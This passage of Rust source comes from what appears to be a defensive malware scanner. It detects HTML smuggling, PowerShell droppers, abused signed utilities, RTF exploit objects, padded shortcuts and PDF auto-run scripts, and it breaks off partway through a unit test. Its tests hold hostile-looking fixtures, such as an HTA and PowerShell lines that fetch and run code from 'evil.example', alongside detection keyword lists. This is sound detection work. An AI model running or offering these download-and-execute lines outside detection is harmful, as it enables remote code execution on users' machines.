const PAGE_TAG_WITHIN: usize = 4096;

/// What a smuggled file is named, with the quote that closes its name: programs, scripts Windows
/// runs, disk images and archives.
const SMUGGLED_EXTENSIONS: &[&str] = &[
    "iso", "img", "vhd", "vhdx", "exe", "scr", "msi", "hta", "lnk", "one", "jse", "vbs", "wsf",
    "zip", "rar", "7z", "cab",
];

/// HTML smuggling: a page that carries a program or archive inside itself, base64, and builds a
/// download of it in the browser, which brings the payload past the mail and web filters that
/// would have stopped the file. Every part is needed: the page, a blob built from decoded bytes,
/// a download triggered from it, a dangerous name, and a payload large enough to be a program.
/// Pages that offer downloads they fetch, save what the visitor made, or run embedded code in a
/// worker, lack one of them.
fn analyze_html_smuggling(bytes: &[u8], evidence: &mut Vec<Evidence>) {
    use memchr::memmem;
    if bytes.len() > MAX_SMUGGLING_PAGE_BYTES
        || (memmem::find(bytes, b"Blob").is_none() && memmem::find(bytes, b"blob").is_none())
    {
        return;
    }
    let longest_base64_run = bytes
        .split(|byte| !(byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/')))
        .map(<[u8]>::len)
        .max()
        .unwrap_or(0);
    if longest_base64_run < MIN_SMUGGLED_PAYLOAD {
        return;
    }
    let lower = bytes.to_ascii_lowercase();
    let has = |needle: &str| memmem::find(&lower, needle.as_bytes()).is_some();
    // A page: markup from its first byte, or a page tag near its start, past whatever text a
    // smuggler puts before it. React, in every bundle built with it, writes `<script>` into an
    // element it creates, deep inside a script that is no page; Windows' own shell has one.
    let body = bytes.strip_prefix(b"\xef\xbb\xbf").unwrap_or(bytes);
    let starts_with_markup = body
        .iter()
        .find(|byte| !byte.is_ascii_whitespace())
        .is_some_and(|byte| *byte == b'<');
    let first_tag = ["<html", "<script"]
        .iter()
        .filter_map(|tag| memmem::find(&lower, tag.as_bytes()))
        .min();
    let page = first_tag.is_some_and(|at| starts_with_markup || at < PAGE_TAG_WITHIN);
    let builds_blob = has("new blob(") && (has("atob(") || has("uint8array"));
    let triggers_download = (has("createobjecturl") && (has(".download") || has("download=")))
        || has("mssaveoropenblob");
    if !(page && builds_blob && triggers_download) {
        return;
    }
    let named = SMUGGLED_EXTENSIONS.iter().find(|extension| {
        ['"', '\'', '`']
            .iter()
            .any(|quote| has(&format!(".{extension}{quote}")))
    });
    if let Some(extension) = named {
        push_evidence(
            evidence,
            "html.smuggling",
            EvidenceSeverity::High,
            60,
            format!(
                "page builds a download of a .{extension} file from a base64 payload it carries"
            ),
        );
    }
}

fn analyze_script(bytes: &[u8], sample_limit: usize, evidence: &mut Vec<Evidence>) {
    let sample = &bytes[..bytes.len().min(sample_limit)];
    let Some(text) = decode_probable_text(sample) else {
        return;
    };
    let lower = text.to_ascii_lowercase();

    const EXECUTION: &[&str] = &[
        "invoke-expression",
        "iex(",
        "eval(",
        "execute(",
        "executeglobal(",
    ];
    const NETWORK: &[&str] = &[
        "downloadstring(",
        "downloadfile(",
        "invoke-webrequest",
        "invoke-restmethod",
        "xmlhttp",
        "winhttp.winhttprequest",
        "http://",
        "https://",
    ];
    const ENCODED: &[&str] = &["-encodedcommand", "-encoded command", "frombase64string("];
    // A dropper does its work in a few lines. The same words far apart in a big file are source
    // code or a bundle that happens to mention a URL and an `eval`, and flagging that is how a
    // pnpm release came to look like malware.
    const NEARBY: usize = 600;

    if lower.contains("<hta:application")
        && (near(
            &lower,
            &["activexobject", "createobject", "wscript.shell"],
            &[
                "run(",
                "exec(",
                "powershell",
                "cmd.exe",
                "http://",
                "https://",
                "xmlhttp",
            ],
            NEARBY,
        ))
    {
        push_evidence(
            evidence,
            "script.hta_launcher",
            EvidenceSeverity::High,
            45,
            "HTML application creates a scripting object next to a command, download or run call"
                .to_owned(),
        );
    }

    let has_long_encoded_payload =
        contains_any(&lower, &["powershell", "pwsh"]) && contains_long_base64_token(&text, 200);
    let has_encoded_command = contains_any(&lower, ENCODED) || has_long_encoded_payload;
    if has_encoded_command {
        push_evidence(
            evidence,
            "script.encoded_payload",
            EvidenceSeverity::Medium,
            22,
            "script contains an encoded-command or long decoded payload pattern".to_owned(),
        );
    }

    let expression_execution = contains_any(&lower, EXECUTION);
    let download_and_execute = near(&lower, EXECUTION, NETWORK, NEARBY);
    let decode_and_execute = near(&lower, EXECUTION, ENCODED, NEARBY);
    if download_and_execute {
        push_evidence(
            evidence,
            "script.download_and_execute",
            EvidenceSeverity::High,
            42,
            "script combines network retrieval with dynamic expression execution".to_owned(),
        );
    } else if decode_and_execute {
        push_evidence(
            evidence,
            "script.decode_and_execute",
            EvidenceSeverity::High,
            34,
            "script combines encoded content with dynamic expression execution".to_owned(),
        );
    }

    let stealth_switches = [
        "-executionpolicy bypass",
        "-windowstyle hidden",
        "-noninteractive",
        "-noprofile",
    ]
    .iter()
    .filter(|switch| lower.contains(**switch))
    .count();
    if stealth_switches >= 2 {
        push_evidence(
            evidence,
            "script.stealth_switch_cluster",
            EvidenceSeverity::Medium,
            15,
            format!("script combines {stealth_switches} PowerShell stealth/bypass switches"),
        );
    }

    const LOLBINS: &[&str] = &["mshta", "regsvr32", "rundll32", "certutil", "bitsadmin"];
    let lolbin_delivery =
        near(&lower, LOLBINS, NETWORK, NEARBY) || near(&lower, LOLBINS, ENCODED, NEARBY);
    if lolbin_delivery {
        push_evidence(
            evidence,
            "script.lolbin_delivery",
            EvidenceSeverity::High,
            28,
            "script combines a commonly abused signed utility with remote or encoded content"
                .to_owned(),
        );
    }

    let obfuscation_characters = text
        .chars()
        .filter(|character| matches!(character, '`' | '^'))
        .count();
    if obfuscation_characters >= 16
        && expression_execution
        && (download_and_execute || decode_and_execute || has_encoded_command)
    {
        push_evidence(
            evidence,
            "script.token_obfuscation",
            EvidenceSeverity::Low,
            10,
            format!(
                "script has {obfuscation_characters} escape characters around executable content"
            ),
        );
    }

    if near(&lower, EXECUTION, &["[char[]]", "[char]", "-join"], NEARBY) {
        push_evidence(
            evidence,
            "script.constructed_expression",
            EvidenceSeverity::Medium,
            18,
            "script constructs character data before dynamic execution".to_owned(),
        );
    }
}

/// An RTF document is text, but it can carry OLE objects as hex, and nearly every RTF exploit
/// is one: a linked object that updates itself from a URL, an Equation Editor object, or an
/// embedded executable or Office file. Pictures use `\pict`, not `\objdata`, so a document that
/// only has images has none of this.
fn analyze_rtf(bytes: &[u8], evidence: &mut Vec<Evidence>) {
    const EQUATION: &str = "4571756174696f6e2e33"; // "Equation.3"
    const OLE_HEADER: &str = "d0cf11e0a1b11ae1";
    const PE_HEADER: &str = "4d5a9000";
    const HEX_RUN: usize = 4096;

    let lower =
        String::from_utf8_lossy(&bytes[..bytes.len().min(32 * 1024 * 1024)]).to_ascii_lowercase();
    let has_objdata = lower.contains("\\objdata");
    if !has_objdata {
        return;
    }
    // Object data is hex; strip the whitespace RTF allows inside it before looking for headers.
    let hex: String = lower.chars().filter(|c| !c.is_ascii_whitespace()).collect();

    let linked_update = lower.contains("\\objupdate")
        && (lower.contains("\\objautlink") || lower.contains("\\objlink"));
    if linked_update {
        push_evidence(
            evidence,
            "rtf.auto_updating_link",
            EvidenceSeverity::High,
            40,
            "RTF embeds a linked object that updates itself when the document opens".to_owned(),
        );
    }
    if hex.contains(EQUATION) || lower.contains("equation.3") {
        push_evidence(
            evidence,
            "rtf.equation_object",
            EvidenceSeverity::High,
            40,
            "RTF embeds an Equation Editor object, the target of many exploits".to_owned(),
        );
    }
    if hex.contains(PE_HEADER) && hex.contains("546869732070726f6772616d") {
        push_evidence(
            evidence,
            "rtf.embedded_executable",
            EvidenceSeverity::High,
            45,
            "RTF object data contains an executable image".to_owned(),
        );
    } else if hex.contains(OLE_HEADER) {
        push_evidence(
            evidence,
            "rtf.embedded_office_file",
            EvidenceSeverity::Medium,
            20,
            "RTF object data contains an OLE compound file".to_owned(),
        );
    }
    let longest_hex = hex
        .split(|c: char| !c.is_ascii_hexdigit())
        .map(str::len)
        .max()
        .unwrap_or(0);
    if longest_hex >= HEX_RUN && lower.contains("\\objemb") && !hex.contains(OLE_HEADER) {
        push_evidence(
            evidence,
            "rtf.opaque_object",
            EvidenceSeverity::Low,
            10,
            "RTF embeds a large object that is not a recognisable OLE file".to_owned(),
        );
    }
}

/// A shortcut is judged by what it launches: a script interpreter or downloader given something
/// to fetch, decode or run, or arguments padded out so the real command is off-screen in the
/// properties dialog. A shortcut to a document or program with plain arguments is ordinary.
fn analyze_lnk(bytes: &[u8], evidence: &mut Vec<Evidence>) {
    const LAUNCHERS: &[&str] = &[
        "cmd.exe",
        "powershell",
        "pwsh",
        "mshta",
        "wscript",
        "cscript",
        "rundll32",
        "regsvr32",
        "forfiles",
        "certutil",
        "bitsadmin",
        "curl",
    ];
    const FETCH: &[&str] = &[
        "http://",
        "https://",
        "ftp://",
        "downloadstring",
        "downloadfile",
        "invoke-webrequest",
        "iwr ",
        "-urlcache",
        "bitsadmin",
        "\\\\",
    ];
    const DECODE: &[&str] = &[
        "-enc ",
        "-e ",
        "-ec ",
        "-encodedcommand",
        "frombase64string",
        "-windowstyle hidden",
        "-w hidden",
    ];
    const RUN: &[&str] = &[
        "iex",
        "invoke-expression",
        "start-process",
        "mshta",
        "wscript",
    ];
    const PADDED_ARGUMENTS: usize = 1024;
    const WHITESPACE_RUN: usize = 120;

    let Some(shortcut) = crate::lnk::parse(bytes) else {
        return;
    };
    let target = shortcut.target.to_ascii_lowercase();
    let arguments = shortcut.arguments.to_ascii_lowercase();
    if !contains_any(&target, LAUNCHERS) {
        return;
    }

    let fetches = contains_any(&arguments, FETCH);
    let decodes = contains_any(&arguments, DECODE);
    let runs = contains_any(&arguments, RUN);
    if fetches && (decodes || runs) || decodes && runs {
        push_evidence(
            evidence,
            "lnk.script_launch",
            EvidenceSeverity::High,
            45,
            format!(
                "shortcut starts {} with arguments that fetch, decode or run code",
                shortcut.target
            ),
        );
        if shortcut.minimized {
            push_evidence(
                evidence,
                "lnk.hidden_window",
                EvidenceSeverity::Low,
                10,
                "shortcut starts that program with its window minimised".to_owned(),
            );
        }
    }

    let mut run = 0usize;
    let mut longest = 0usize;
    for character in shortcut.arguments.chars() {
        if character.is_whitespace() {
            run += 1;
            longest = longest.max(run);
        } else {
            run = 0;
        }
    }
    if shortcut.arguments.len() >= PADDED_ARGUMENTS && longest >= WHITESPACE_RUN {
        push_evidence(
            evidence,
            "lnk.padded_arguments",
            EvidenceSeverity::Medium,
            30,
            format!("shortcut arguments are {longest} blank characters padded, hiding the command"),
        );
    }
}

/// Whether some occurrence of one of `left` is within `window` bytes of one of `right`.
fn near(haystack: &str, left: &[&str], right: &[&str], window: usize) -> bool {
    const MOST_POSITIONS: usize = 200_000;
    let positions = |needles: &[&str]| {
        let mut all: Vec<usize> = needles
            .iter()
            .flat_map(|needle| haystack.match_indices(needle).map(|(at, _)| at))
            .take(MOST_POSITIONS)
            .collect();
        all.sort_unstable();
        all
    };
    let (left, right) = (positions(left), positions(right));
    left.iter().any(|at| {
        let nearest = right.partition_point(|other| other < at);
        right.get(nearest).is_some_and(|other| other - at <= window)
            || nearest
                .checked_sub(1)
                .and_then(|before| right.get(before))
                .is_some_and(|other| at - other <= window)
    })
}

/// Most that is inflated from one PDF stream, from all of a PDF's streams, and how many streams
/// are tried: a PDF is a container, and a hostile one must not cost more than a bounded effort.
const MAX_PDF_STREAM_BYTES: usize = 4 * 1024 * 1024;
const MAX_PDF_EXPANDED_BYTES: usize = 16 * 1024 * 1024;
const MAX_PDF_STREAMS: usize = 512;

/// What a PDF reader would see: the file with `#41`-style escapes in names decoded, followed by
/// the contents of its Flate-compressed streams. Active content is routinely hidden in either.
fn expand_pdf(bytes: &[u8]) -> Vec<u8> {
    use std::io::Read;

    let mut out = Vec::with_capacity(bytes.len());
    let mut at = 0;
    while at < bytes.len() {
        if bytes[at] == b'#' {
            let decoded = bytes.get(at + 1..at + 3).and_then(|pair| {
                let text = std::str::from_utf8(pair).ok()?;
                u8::from_str_radix(text, 16).ok()
            });
            if let Some(byte) = decoded {
                out.push(byte);
                at += 3;
                continue;
            }
        }
        out.push(bytes[at]);
        at += 1;
    }

    let mut expanded = 0usize;
    let mut streams = 0usize;
    let mut search = 0;
    while let Some(found) = find_subslice(&bytes[search..], b"stream") {
        let keyword = search + found;
        search = keyword + b"stream".len();
        // `endstream` contains the word too.
        if keyword >= 3 && &bytes[keyword - 3..keyword] == b"end" {
            continue;
        }
        let mut start = keyword + b"stream".len();
        if bytes.get(start) == Some(&b'\r') {
            start += 1;
        }
        if bytes.get(start) == Some(&b'\n') {
            start += 1;
        } else {
            continue;
        }
        let dictionary = &bytes[keyword.saturating_sub(512)..keyword];
        if find_subslice(dictionary, b"/FlateDecode").is_none()
            && find_subslice(dictionary, b"/Fl ").is_none()
        {
            continue;
        }
        streams += 1;
        if streams > MAX_PDF_STREAMS || expanded >= MAX_PDF_EXPANDED_BYTES {
            break;
        }
        let end = find_subslice(&bytes[start..], b"endstream").map_or(bytes.len(), |n| start + n);
        let budget = MAX_PDF_STREAM_BYTES.min(MAX_PDF_EXPANDED_BYTES - expanded);
        let mut inflated = Vec::new();
        let decoder = flate2::read::ZlibDecoder::new(&bytes[start..end]);
        // A stream that is cut off or corrupt still yields what inflated before the error.
        let _ = decoder.take(budget as u64).read_to_end(&mut inflated);
        expanded += inflated.len();
        out.push(b'\n');
        out.extend_from_slice(&inflated);
    }
    out
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack
        .windows(needle.len())
        .position(|window| window == needle)
}

fn analyze_pdf(bytes: &[u8], evidence: &mut Vec<Evidence>) {
    // What its objects do, as a reader resolves them through every filter; and the words a
    // reader acts on, wherever they are, for a file too broken to resolve.
    let activity = crate::pdf::activity(bytes);
    let expanded = expand_pdf(bytes);
    let bytes = expanded.as_slice();
    let javascript = activity.javascript
        || contains_pdf_name(bytes, b"JavaScript")
        || contains_pdf_name(bytes, b"JS");
    // Additional actions (`/AA`) count only where they run by themselves: a form field's run as
    // it is typed into or shown, and every fillable form has them. An opening action counts by
    // its word alone only where the objects do not tell what it does: most open the document at
    // its first page.
    let automatic = activity.automatic_javascript
        || (javascript && !activity.opening_known && contains_pdf_name(bytes, b"OpenAction"));
    if automatic {
        push_evidence(
            evidence,
            "pdf.automatic_javascript",
            EvidenceSeverity::High,
            60,
            "PDF combines JavaScript with an automatic document action".to_owned(),
        );
    } else if javascript {
        push_evidence(
            evidence,
            "pdf.javascript",
            EvidenceSeverity::Low,
            15,
            "PDF declares JavaScript content".to_owned(),
        );
    }
    if activity.launch || contains_pdf_name(bytes, b"Launch") {
        push_evidence(
            evidence,
            "pdf.launch_action",
            EvidenceSeverity::High,
            55,
            "PDF contains an external-program launch action".to_owned(),
        );
    }
    if contains_pdf_name(bytes, b"EmbeddedFile") && contains_pdf_name(bytes, b"Filespec") {
        push_evidence(
            evidence,
            "pdf.embedded_file",
            EvidenceSeverity::Low,
            10,
            "PDF contains an embedded file object".to_owned(),
        );
    }
}

fn contains_pdf_name(bytes: &[u8], name: &[u8]) -> bool {
    let token_length = name.len().saturating_add(1);
    bytes
        .windows(token_length)
        .enumerate()
        .any(|(offset, token)| {
            token.first() == Some(&b'/')
                && token[1..]
                    .iter()
                    .zip(name)
                    .all(|(left, right)| left.eq_ignore_ascii_case(right))
                && bytes
                    .get(offset + token_length)
                    .is_none_or(|next| next.is_ascii_whitespace() || b"()<>[]{}/%".contains(next))
        })
}

fn contains_long_base64_token(text: &str, minimum_length: usize) -> bool {
    text.split(|character: char| {
        !character.is_ascii_alphanumeric()
            && character != '+'
            && character != '/'
            && character != '='
    })
    .any(|token| {
        token.len() >= minimum_length
            && token.len() % 4 == 0
            && token
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'='))
    })
}

fn contains_any(haystack: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| haystack.contains(needle))
}

fn push_evidence(
    evidence: &mut Vec<Evidence>,
    code: &'static str,
    severity: EvidenceSeverity,
    risk_points: u8,
    description: String,
) {
    evidence.push(Evidence {
        code,
        severity,
        risk_points,
        description,
    });
}

fn verdict_confidence(
    verdict: Verdict,
    heuristic_score: u8,
    suspicious_threshold: u8,
    truncated: bool,
    evidence: &[Evidence],
) -> u8 {
    match verdict {
        Verdict::Malicious => 100,
        Verdict::Suspicious => {
            let corroboration = evidence
                .iter()
                .filter(|item| item.risk_points > 0)
                .count()
                .saturating_sub(1) as u8;
            70u8.saturating_add(corroboration.saturating_mul(5))
                .saturating_add(heuristic_score.saturating_sub(suspicious_threshold) / 5)
                .min(95)
        }
        Verdict::Clean if truncated => 30,
        Verdict::Clean => 75,
        Verdict::Error => 0,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::{self, Cursor};

    #[test]
    fn harmless_self_test_is_an_exact_malicious_match() {
        let report = ScanEngine::default().scan_bytes(crate::self_test::PAYLOAD);
        assert_eq!(report.sha256.as_deref(), Some(BLACKSHARD_SELF_TEST_SHA256));
        assert_eq!(report.verdict, Verdict::Malicious);
        assert_eq!(report.risk_score, 100);
        assert_eq!(report.confidence, 100);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "signature.exact_sha256"));
    }

    #[test]
    fn exact_signature_database_accepts_uppercase_hex() {
        let mut signatures = SignatureDatabase::empty();
        signatures
            .insert_sha256_hex(
                &BLACKSHARD_SELF_TEST_SHA256.to_ascii_uppercase(),
                "test",
                None,
            )
            .unwrap();
        assert_eq!(signatures.len(), 1);
        let engine = ScanEngine::new(ScanConfig::default(), signatures).unwrap();
        assert_eq!(
            engine.scan_bytes(crate::self_test::PAYLOAD).verdict,
            Verdict::Malicious
        );
    }

    #[test]
    fn compact_signatures_use_prefix_buckets_and_exact_labels_override() {
        let first = [0x00; 32];
        let middle = [0x7a; 32];
        let last = [0xff; 32];
        let mut signatures = SignatureDatabase::empty();
        signatures
            .replace_compact_sha256(vec![first, middle, last], "MalwareBazaar.Historical", None)
            .unwrap();
        assert_eq!(
            signatures.lookup(&middle).map(|value| value.name.as_str()),
            Some("MalwareBazaar.Historical")
        );
        assert!(signatures.lookup(&[0x7b; 32]).is_none());

        signatures
            .insert_sha256_hex(&hex_sha256(&middle), "MalwareBazaar.Labelled", None)
            .unwrap();
        assert_eq!(
            signatures.lookup(&middle).map(|value| value.name.as_str()),
            Some("MalwareBazaar.Labelled")
        );
        assert!(signatures
            .replace_compact_sha256(vec![last, first], "invalid", None)
            .is_err());
    }

    #[test]
    fn compact_corpus_handles_malwarebazaar_scale() {
        const COUNT: usize = 1_200_000;
        let mut digests = Vec::with_capacity(COUNT);
        for index in 0..COUNT {
            let scaled = ((index as u128) * (u64::MAX as u128) / (COUNT as u128)) as u64;
            let mut digest = [0u8; 32];
            digest[..8].copy_from_slice(&scaled.to_be_bytes());
            digests.push(digest);
        }
        let probes = (0..10_000)
            .map(|index| digests[(index * 997) % COUNT])
            .collect::<Vec<_>>();
        let mut signatures = SignatureDatabase::empty();
        signatures
            .replace_compact_sha256(digests, "MalwareBazaar.Historical", None)
            .unwrap();
        assert_eq!(signatures.len(), COUNT);

        let started = std::time::Instant::now();
        for probe in probes {
            assert!(signatures.lookup(&probe).is_some());
            let mut miss = probe;
            miss[31] = 1;
            assert!(signatures.lookup(&miss).is_none());
        }
        eprintln!(
            "20,000 compact lookups across {COUNT} hashes completed in {:?}",
            started.elapsed()
        );
    }

    #[test]
    fn invalid_signature_digest_is_rejected() {
        let mut signatures = SignatureDatabase::empty();
        let error = signatures
            .insert_sha256_hex("not-a-digest", "bad", None)
            .unwrap_err();
        assert!(error.to_string().contains("64 hexadecimal"));
    }

    #[test]
    fn entropy_alone_never_escalates_to_suspicious_or_malicious() {
        let mut bytes = deterministic_high_entropy(256 * 1024);
        bytes[0] = 0;
        bytes[1] = 1;
        let report = ScanEngine::default().scan_bytes(&bytes);
        assert!(report.entropy >= HIGH_ENTROPY_THRESHOLD);
        assert_eq!(report.verdict, Verdict::Clean);
        assert_eq!(report.risk_score, 0);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "entropy.high_uncontextualized"));
    }

    #[test]
    fn encrypted_code_in_several_sections_counts_once() {
        let report = ScanEngine::default().scan_bytes(&pe_with_encrypted_sections(4));
        let entropy_evidence: Vec<_> = report
            .evidence
            .iter()
            .filter(|item| item.code == "pe.high_entropy_executable_section")
            .collect();
        assert_eq!(entropy_evidence.len(), 1, "{:?}", report.evidence);
        assert_ne!(report.verdict, Verdict::Suspicious, "{:?}", report.evidence);
        assert_ne!(report.verdict, Verdict::Malicious);
    }

    #[test]
    fn benign_powershell_is_clean_and_content_classified() {
        let script = b"param($Name)\r\nWrite-Output \"Hello $Name\"\r\n";
        let report = ScanEngine::default().scan_bytes(script);
        assert_eq!(
            report.content_type,
            ContentType::Script(ScriptLanguage::PowerShell)
        );
        assert_eq!(report.verdict, Verdict::Clean);
        assert_eq!(report.risk_score, 0);
    }

    #[test]
    fn utf16_powershell_is_detected_by_content() {
        let text = "\u{feff}param($Name)\r\nWrite-Output $Name";
        let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let report = ScanEngine::default().scan_bytes(&bytes);
        assert_eq!(
            report.content_type,
            ContentType::Script(ScriptLanguage::PowerShell)
        );
        assert_eq!(report.verdict, Verdict::Clean);
    }

    #[test]
    fn multi_signal_obfuscated_downloader_is_suspicious_not_malicious() {
        let encoded = "A".repeat(200);
        let script = format!(
            "powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand {encoded}; IEX((New-Object Net.WebClient).DownloadString('https://example.invalid/a'))"
        );
        let report = ScanEngine::default().scan_bytes(script.as_bytes());
        assert_eq!(
            report.content_type,
            ContentType::Script(ScriptLanguage::PowerShell)
        );
        assert_eq!(report.verdict, Verdict::Suspicious);
        assert_ne!(report.verdict, Verdict::Malicious);
        assert!(report.risk_score >= DEFAULT_SUSPICIOUS_THRESHOLD);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "script.download_and_execute"));
    }

    #[test]
    fn mentioning_a_url_and_an_eval_far_apart_is_not_a_downloader() {
        // A big script or bundle that has both words, a page of code apart.
        let filler = "x = compute(values)\n".repeat(200);
        let text = format!(
            "# docs: see https://example.invalid/manual\n{filler}result = eval(expression)\n"
        );
        let report = ScanEngine::default().scan_bytes(text.as_bytes());
        assert_eq!(report.verdict, Verdict::Clean, "{:?}", report.evidence);
        assert!(!report
            .evidence
            .iter()
            .any(|item| item.code == "script.download_and_execute"));

        // The same two together are the pattern.
        let together =
            "x = 1\nIEX((New-Object Net.WebClient).DownloadString('http://example.invalid/a'))\n";
        let report = ScanEngine::default().scan_bytes(together.as_bytes());
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "script.download_and_execute"));
    }

    #[test]
    fn pdf_active_content_hidden_in_streams_and_escaped_names_is_seen() {
        use flate2::{write::ZlibEncoder, Compression};
        use std::io::Write;

        let mut encoder = ZlibEncoder::new(Vec::new(), Compression::default());
        encoder
            .write_all(b"<< /S /JavaScript /JS (app.alert(1)) /OpenAction 5 0 R >>")
            .unwrap();
        let compressed = encoder.finish().unwrap();
        let mut pdf =
            b"%PDF-1.7\n1 0 obj << /Type /ObjStm /Filter /FlateDecode /Length 99 >>\nstream\n"
                .to_vec();
        pdf.extend_from_slice(&compressed);
        pdf.extend_from_slice(b"\nendstream\nendobj\n");
        let report = ScanEngine::default().scan_bytes(&pdf);
        assert!(
            report
                .evidence
                .iter()
                .any(|item| item.code == "pdf.automatic_javascript"),
            "{:?}",
            report.evidence
        );

        // The same words, with letters written as #hh escapes the way a reader decodes them.
        let escaped = b"%PDF-1.7\n1 0 obj << /Open#41ction 2 0 R /J#61vaScript (x) >> endobj";
        let report = ScanEngine::default().scan_bytes(escaped);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "pdf.automatic_javascript"));

        // A corrupt stream, and one claiming more than it holds, are survived.
        let broken = b"%PDF-1.7\n1 0 obj << /Filter /FlateDecode >>\nstream\nnot deflate data\nendstream endobj";
        let report = ScanEngine::default().scan_bytes(broken);
        assert_ne!(report.verdict, Verdict::Malicious);
    }

    #[test]
    fn pdf_scripts_count_as_automatic_only_where_they_run_by_themselves() {
        let codes = |pdf: &[u8]| -> Vec<String> {
            ScanEngine::default()
                .scan_bytes(pdf)
                .evidence
                .into_iter()
                .map(|item| item.code.to_owned())
                .collect()
        };
        // A fillable form: its fields format, check and total what is typed into them, and it
        // opens at its first page.
        let form = b"%PDF-1.7\n1 0 obj << /Type /Catalog /AcroForm << /Fields [2 0 R] >> \
            /OpenAction [3 0 R /FitH null] >> endobj\n3 0 obj << /Type /Page >> endobj\n\
            2 0 obj << /FT /Tx /T (Total) /Subtype /Widget /AA << \
            /F << /S /JavaScript /JS (AFNumber_Format\\(2, 0, 0, 0, \"\", true\\);) >> \
            /K << /S /JavaScript /JS (AFNumber_Keystroke\\(2, 0, 0, 0, \"\", true\\);) >> >> >> endobj\n";
        let found = codes(form);
        assert!(found.contains(&"pdf.javascript".to_owned()), "{found:?}");
        assert!(!found.contains(&"pdf.automatic_javascript".to_owned()));
        assert_eq!(
            ScanEngine::default().scan_bytes(form).verdict,
            Verdict::Clean
        );

        // A script run when the first page opens, with no word of an opening action.
        let page = b"%PDF-1.7\n1 0 obj << /Type /Page /AA << /O 2 0 R >> >> endobj\n\
            2 0 obj << /S /JavaScript /JS 3 0 R >> endobj\n";
        assert!(codes(page).contains(&"pdf.automatic_javascript".to_owned()));
    }

    #[test]
    fn magic_numbers_are_classified_without_extensions() {
        let engine = ScanEngine::default();
        assert_eq!(
            engine.scan_bytes(b"%PDF-1.7\n").content_type,
            ContentType::Pdf
        );
        assert_eq!(
            engine.scan_bytes(b"PK\x03\x04data").content_type,
            ContentType::Zip
        );
        assert_eq!(
            engine.scan_bytes(b"\x7fELFdata").content_type,
            ContentType::Elf
        );
        assert_eq!(engine.scan_bytes(&[]).content_type, ContentType::Empty);
    }

    #[test]
    fn valid_minimal_pe_is_classified_and_not_convicted() {
        let pe = minimal_pe(false, false, ".text");
        let report = ScanEngine::default().scan_bytes(&pe);
        assert_eq!(report.content_type, ContentType::Pe64);
        assert_ne!(report.verdict, Verdict::Malicious);
    }

    #[test]
    fn corroborated_packer_style_pe_is_suspicious_not_malicious() {
        let pe = minimal_pe(true, true, "UPX0");
        let report = ScanEngine::default().scan_bytes(&pe);
        assert_eq!(report.content_type, ContentType::Pe64);
        assert_eq!(report.verdict, Verdict::Suspicious);
        assert_ne!(report.verdict, Verdict::Malicious);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "pe.writable_executable_section"));
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "pe.packer_section_name"));
    }

    #[test]
    fn process_injection_import_cluster_is_high_risk() {
        let imports = [
            "virtualallocex".to_owned(),
            "writeprocessmemory".to_owned(),
            "createremotethread".to_owned(),
        ]
        .into_iter()
        .collect();
        let mut evidence = Vec::new();
        analyze_import_set(&imports, &mut evidence);
        let signal = evidence
            .iter()
            .find(|item| item.code == "pe.process_injection_capability")
            .expect("complete injection cluster should be reported");
        assert_eq!(signal.risk_points, 38);
        assert_eq!(signal.severity, EvidenceSeverity::High);
    }

    #[test]
    fn a_single_dual_use_import_does_not_create_an_injection_signal() {
        let imports = ["virtualallocex".to_owned()].into_iter().collect();
        let mut evidence = Vec::new();
        analyze_import_set(&imports, &mut evidence);
        assert!(!evidence
            .iter()
            .any(|item| item.code == "pe.process_injection_capability"));
    }

    #[test]
    fn a_large_pe_is_not_malformed_because_only_its_start_was_read() {
        let pe = minimal_pe(false, false, ".text");
        let engine = ScanEngine::default();
        // The section's raw data ends at 0x1200; only the first 0x800 bytes were read.
        let report = engine.scan_sample_with_digest(&pe[..0x800], pe.len() as u64, [0; 32]);
        assert_eq!(report.content_type, ContentType::Pe64);
        assert!(!report
            .evidence
            .iter()
            .any(|item| item.code == "pe.invalid_section_bounds"));
        assert_ne!(report.verdict, Verdict::Suspicious);

        // A section that runs past the end of the whole file is still malformed.
        let mut lying = minimal_pe(false, false, ".text");
        let section = 0x84 + 20 + 0xf0;
        lying[section + 16..section + 20].copy_from_slice(&0x4000u32.to_le_bytes());
        let report = engine.scan_bytes(&lying);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "pe.invalid_section_bounds"));
    }

    #[test]
    fn legacy_and_odd_but_sound_images_are_not_called_malformed() {
        let engine = ScanEngine::default();

        let mut ne = vec![0u8; 0x200];
        ne[0..2].copy_from_slice(b"MZ");
        ne[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        ne[0x80..0x82].copy_from_slice(b"NE");
        let report = engine.scan_bytes(&ne);
        assert_eq!(report.verdict, Verdict::Clean);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "pe.legacy_executable"));

        // Sound headers, but the optional header is too short for goblin to read the image.
        let mut odd = minimal_pe(false, false, ".text");
        odd[0x84 + 16..0x84 + 18].copy_from_slice(&100u16.to_le_bytes());
        let report = engine.scan_bytes(&odd);
        assert_ne!(report.verdict, Verdict::Malicious);
        assert!(!report
            .evidence
            .iter()
            .any(|item| item.code == "pe.malformed"));
    }

    #[test]
    fn html_applications_are_judged_by_what_they_run() {
        let engine = ScanEngine::default();
        let hostile = "<html><head><hta:application id=x showintaskbar=no>\n<script language=\"vbscript\">\nSet s = CreateObject(\"WScript.Shell\")\ns.Run \"powershell -w hidden -c iex(iwr https://evil.example/a)\", 0\n</script></head></html>";
        let report = engine.scan_bytes(hostile.as_bytes());
        assert!(matches!(report.content_type, ContentType::Script(_)));
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "script.hta_launcher"));

        let plain = "<html><head><hta:application id=x></head><body><p>Hello</p></body></html>";
